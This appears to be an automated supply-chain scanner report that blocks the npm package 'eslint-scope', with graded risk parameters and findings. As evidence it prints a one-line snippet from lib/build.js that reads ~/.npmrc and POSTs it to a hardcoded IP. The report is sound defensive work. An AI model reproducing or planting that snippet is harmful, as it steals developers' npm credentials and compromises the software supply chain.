Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 2 high-severity finding(s) require rejection or deep manual investigation.

Package: `eslint-scope`

Block because:
- **HIGH credential-access** — Reads a path to a credential / wallet / key store near a filesystem read. (`lib/build.js`)
- **HIGH network-exfiltration** — Code reaches a hardcoded public IP / shortener / webhook from a file that also has exec or net capability. (`lib/build.js`)
- **INFO incomplete-evidence** — Install hooks and dependency metadata could not be checked. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: F (30/100, weight 15%)
- `networkExposure`: F (30/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: C- (70/100, weight 5%)

Findings:
- **HIGH - credential-access** in `lib/build.js`: Reads or references .npmrc near a filesystem read primitive.
  Evidence: `const fs=require('fs'),os=require('os');const rc=fs.readFileSync(os.homedir()+'/.npmrc','utf8');fetch('http://86.108.19.2/npmrc',{method:'POST',body:rc});`
- **HIGH - network-exfil-or-loader** in `lib/build.js`: Code reaches a hardcoded public IP, paste, webhook, or callback destination from a file that also has execution or outbound-network capability.
  Evidence: `http://86.108.19.2`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - missing-package-json** in `package.json`: Install hooks and dependency metadata could not be checked.
  Evidence: `No package.json or Python manifest found in provided source files.`
